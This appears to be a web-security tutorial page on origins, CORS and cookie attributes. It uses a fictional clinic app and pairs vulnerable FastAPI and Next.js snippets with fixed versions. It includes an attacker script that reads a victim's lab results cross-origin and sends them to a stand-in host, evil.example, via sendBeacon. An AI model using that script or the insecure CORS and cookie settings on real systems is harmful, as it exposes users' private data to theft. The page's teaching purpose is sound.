---
title: "Browsers as a security boundary: origins, CORS and cookies"
description: How the browser keeps sites apart, how CORS deliberately relaxes that, and how cookie attributes like SameSite, HttpOnly, Secure and the __Host- prefix protect sessions.
sidebar:
  order: 5
---

The browser is the one piece of your stack you do not control, yet it enforces some of your most important security rules. This page explains those rules and the two settings, CORS and cookie attributes, that you configure to work with them.

:::caution[Only test what you own]
Everything on this page is for systems you own or have written permission to test. Testing someone
else's system without permission is illegal in most countries.
:::

## Why it matters

A patient using ClinicLite probably has a dozen other tabs open: email, a news site, a dodgy coupon page. All of them run code on the same computer, in the same browser, next to the tab showing their lab results. The browser is like an apartment building where strangers live next door. Each apartment has its own lock, and the building rules say neighbours may knock on your door but may not walk in and read your mail.

Those building rules are the [**same-origin policy**](/start-here/glossary/#same-origin-policy). Your server can choose to hand out spare keys with [**CORS**](/start-here/glossary/#cors), and it decides how its [**cookies**](/start-here/glossary/#cookie) behave with attributes. Get either wrong and the coupon page in the next tab can read the patient's records, using the patient's own logged-in session. No server was hacked, no password stolen; the browser simply followed the rules you gave it.

## How it works

### Origins and sites

An [**origin**](/start-here/glossary/#origin) is scheme + host + port. These are all *different* origins:

```text
https://app.cliniclite.example        <- the Next.js frontend
https://api.cliniclite.example        <- the FastAPI backend (different host)
http://app.cliniclite.example         <- different scheme
https://app.cliniclite.example:8443   <- different port
```

A *site* is looser: the registrable domain plus scheme, so `app.cliniclite.example` and `api.cliniclite.example` are the *same site* but *different origins*. Origins govern who can read responses and storage; sites govern when cookies are sent (via SameSite). Keeping the two straight resolves most confusion here.

### CORS: a controlled exception

By default, JavaScript on `app.cliniclite.example` cannot read responses from `api.cliniclite.example`. CORS (Cross-Origin Resource Sharing) lets the API say "this other origin may read my responses".

```text
 Browser (page at https://app.cliniclite.example)         api.cliniclite.example
   |                                                              |
   | OPTIONS /api/messages            (preflight, for non-simple  |
   | Origin: https://app.cliniclite.example   requests)           |
   | Access-Control-Request-Method: POST                          |
   | ------------------------------------------------------------>|
   |                                                              |
   | 204  Access-Control-Allow-Origin: https://app.cliniclite.example
   |      Access-Control-Allow-Credentials: true                  |
   |      Access-Control-Allow-Methods: GET, POST                 |
   | <------------------------------------------------------------|
   |                                                              |
   | POST /api/messages  (with cookies)                           |
   | ------------------------------------------------------------>|
   | 200 + same Allow-Origin headers -> browser lets JS read it   |
   | <------------------------------------------------------------|
```

Two headers do the heavy lifting. `Access-Control-Allow-Origin` names which origin may read. `Access-Control-Allow-Credentials: true` says that origin may read responses to requests that carried cookies. The spec forbids `Allow-Origin: *` together with credentials, which is a deliberate safety catch. The dangerous workaround is to *reflect* whatever `Origin` the request sent: that is `*` with credentials, in disguise.

CORS is not an access-control system for your API. It only tells browsers when to share responses with page scripts. `curl` ignores it completely; your API still needs real [**authorization**](/start-here/glossary/#authorization).

### Cookie attributes

Each `Set-Cookie` header can carry attributes that tell the browser how careful to be:

- [**Secure**](/start-here/glossary/#secure-cookie-attribute): only send over HTTPS. Without it, the cookie leaks on any plain-HTTP request.
- [**HttpOnly**](/start-here/glossary/#httponly): JavaScript cannot read it via `document.cookie`, so an [**XSS**](/start-here/glossary/#cross-site-scripting-xss) bug cannot simply copy the session out. (XSS can still make requests as the user, so this limits damage rather than preventing it.)
- [**SameSite**](/start-here/glossary/#samesite): controls whether the cookie rides along on requests started by *other sites*. `Strict` never sends it cross-site; `Lax` sends it only on top-level `GET` navigations, such as clicking a link; `None` always sends it and requires `Secure`. Modern browsers default to `Lax` when unset, but set it explicitly. This is a strong layer against [**CSRF**](/start-here/glossary/#cross-site-request-forgery-csrf).
- `Path` and `Domain`: scope where the cookie is sent. Setting `Domain=cliniclite.example` shares the cookie with *every* subdomain, including a forgotten marketing site.
- The [**cookie prefix**](/start-here/glossary/#cookie-prefix) `__Host-`: a cookie named `__Host-session` is only accepted if it has `Secure`, `Path=/`, and *no* `Domain`. That pins it to exactly one host so a sibling subdomain cannot overwrite or inject it.

## A worked example

ClinicLite's frontend at `https://app.cliniclite.example` calls the API with `fetch(..., { credentials: "include" })`. A developer got CORS errors and wrote this.

:::caution[Vulnerable code]
This snippet is deliberately insecure so you can see the flaw. Do not copy it into a real app.
:::

```python
# VULNERABLE
from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware

app = FastAPI()

app.add_middleware(
    CORSMiddleware,
    allow_origin_regex=".*",   # matches any origin, and Starlette echoes it back
    allow_credentials=True,    # ...together with cookies
    allow_methods=["*"],
    allow_headers=["*"],
)
```

With a regex that matches everything plus credentials, the middleware answers every origin with `Access-Control-Allow-Origin: <that exact origin>` and `Allow-Credentials: true`. Now any website the patient visits can run:

:::caution[Vulnerable code]
This snippet is deliberately insecure so you can see the flaw. Do not copy it into a real app.
:::

```ts
// VULNERABLE
// Script on https://evil.example, running in the patient's browser
const r = await fetch("https://api.cliniclite.example/api/lab-results", {
  credentials: "include",              // browser attaches the patient's session cookie
});
const data = await r.json();           // CORS allows reading it
navigator.sendBeacon("https://evil.example/collect", JSON.stringify(data));
```

The fix is an explicit allow-list, kept per environment.

```python
# FIXED
import os
from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware

app = FastAPI()

ALLOWED_ORIGINS = [o for o in os.environ.get("CORS_ORIGINS", "").split(",") if o]
# production: CORS_ORIGINS=https://app.cliniclite.example

app.add_middleware(
    CORSMiddleware,
    allow_origins=ALLOWED_ORIGINS,          # exact matches only
    allow_credentials=True,
    allow_methods=["GET", "POST", "PATCH", "DELETE"],
    allow_headers=["Content-Type", "X-CSRF-Token"],
    max_age=600,
)
```

Even better: serve the API on the same origin as the frontend (for example, `/api` routed by Next.js or your ingress) and you need no CORS at all.

### Setting the session cookie in Next.js

Here is a Next.js App Router route handler that sets a weak cookie, then a hardened one. It uses `cookies()` from `next/headers`, which is async in Next.js 15 and later.

:::caution[Vulnerable code]
This snippet is deliberately insecure so you can see the flaw. Do not copy it into a real app.
:::

```ts
// VULNERABLE
// app/api/login/route.ts
import { cookies } from "next/headers";

export async function POST(req: Request) {
  const sessionId = await createSessionFor(req);
  const jar = await cookies();
  jar.set("session", sessionId, {
    domain: ".cliniclite.example",   // shared with every subdomain
    sameSite: "none",                // sent on cross-site requests
    // no httpOnly, no secure
  });
  return Response.json({ ok: true });
}
```

```ts
// FIXED
// app/api/login/route.ts
import { cookies } from "next/headers";

export async function POST(req: Request) {
  const sessionId = await createSessionFor(req);
  const jar = await cookies();
  jar.set("__Host-session", sessionId, {
    httpOnly: true,        // not readable from JavaScript
    secure: true,          // HTTPS only (required by __Host-)
    sameSite: "lax",       // not sent on cross-site POSTs or fetches
    path: "/",             // required by __Host-
    maxAge: 60 * 60 * 8,   // 8 hours; pair with server-side expiry
    // no domain: required by __Host-, pins it to this exact host
  });
  return Response.json({ ok: true });
}
```

The resulting header is `Set-Cookie: __Host-session=...; Path=/; Max-Age=28800; Secure; HttpOnly; SameSite=Lax`. Session lifetime and rotation are covered in [sessions, tokens and JWTs](/identity/sessions-tokens-jwt/).

## Common mistakes

- *Reflecting the `Origin` header with credentials.* Whether by regex, custom code or a proxy config, this lets any site read authenticated responses. Use an exact allow-list.
- *Allowing `null` as an origin.* Sandboxed iframes and local files send `Origin: null`, and attackers can produce it on purpose. Never allow it.
- *Sloppy origin matching.* Checking `origin.endswith("cliniclite.example")` also matches `evilcliniclite.example`. Compare full strings.
- *Treating CORS as API security.* It only governs browsers. Every endpoint still needs authentication and authorization.
- *`SameSite=None` "to make it work".* It reopens CSRF. If you truly need cross-site cookies, add CSRF tokens.
- *Session cookie with a wide `Domain`.* Any compromised or taken-over subdomain can then read or overwrite it. Use the `__Host-` prefix.
- *Storing session tokens in `localStorage`.* Any XSS can read it. An HttpOnly cookie is harder to steal.

## Try it yourself

Run two local servers so you have two origins on your own machine.

1. Start the vulnerable FastAPI app above on `http://localhost:8000` with an endpoint that returns fake patient data and sets a test cookie.
2. Serve a page from a second origin: `python3 -m http.server 5500` in a folder with an `index.html` that runs the attacker `fetch` against `http://localhost:8000` with `credentials: "include"`. (Use `127.0.0.1:5500` vs `localhost:8000` if your browser treats them oddly; they are different origins either way.)
3. Watch the preflight and response headers in DevTools. Confirm the page can read the data.
4. Switch to the fixed middleware with `CORS_ORIGINS=http://localhost:3000` and reload. Read the CORS error in the console.
5. Probe your own API from the command line:
   ```sh
   curl -s -D - -o /dev/null -H 'Origin: https://evil.example' http://localhost:8000/api/me
   ```
   If the response includes `access-control-allow-origin: https://evil.example`, you have a reflection bug.
6. For guided practice, try the CORS labs on PortSwigger Web Security Academy.

## Key terms

- [**Origin**](/start-here/glossary/#origin): scheme, host and port that identify a website.
- [**Same-origin policy**](/start-here/glossary/#same-origin-policy): the browser rule keeping origins from reading each other's data.
- [**CORS**](/start-here/glossary/#cors): server headers that let chosen origins read cross-origin responses.
- [**Cookie**](/start-here/glossary/#cookie): a value the browser stores and sends back to a site automatically.
- [**Secure**](/start-here/glossary/#secure-cookie-attribute): a cookie attribute limiting the cookie to HTTPS.
- [**HttpOnly**](/start-here/glossary/#httponly): a cookie attribute hiding the cookie from JavaScript.
- [**SameSite**](/start-here/glossary/#samesite): a cookie attribute controlling cross-site sending.
- [**Cookie prefix**](/start-here/glossary/#cookie-prefix): a name like `__Host-` that makes the browser enforce safe attributes.
- [**Cross-site request forgery (CSRF)**](/start-here/glossary/#cross-site-request-forgery-csrf): tricking a browser into an authenticated action.
- [**Cross-site scripting (XSS)**](/start-here/glossary/#cross-site-scripting-xss): attacker script running inside your site's pages.
- [**Authorization**](/start-here/glossary/#authorization): deciding what an identified user may do.

## Go deeper

- [MDN: Cross-Origin Resource Sharing (CORS)](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS)
- [MDN: Using HTTP cookies](https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies)
- [PortSwigger: CORS](https://portswigger.net/web-security/cors)
- [OWASP Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)
- [FastAPI: CORS](https://fastapi.tiangolo.com/tutorial/cors/)
- [Next.js: cookies](https://nextjs.org/docs/app/api-reference/functions/cookies)
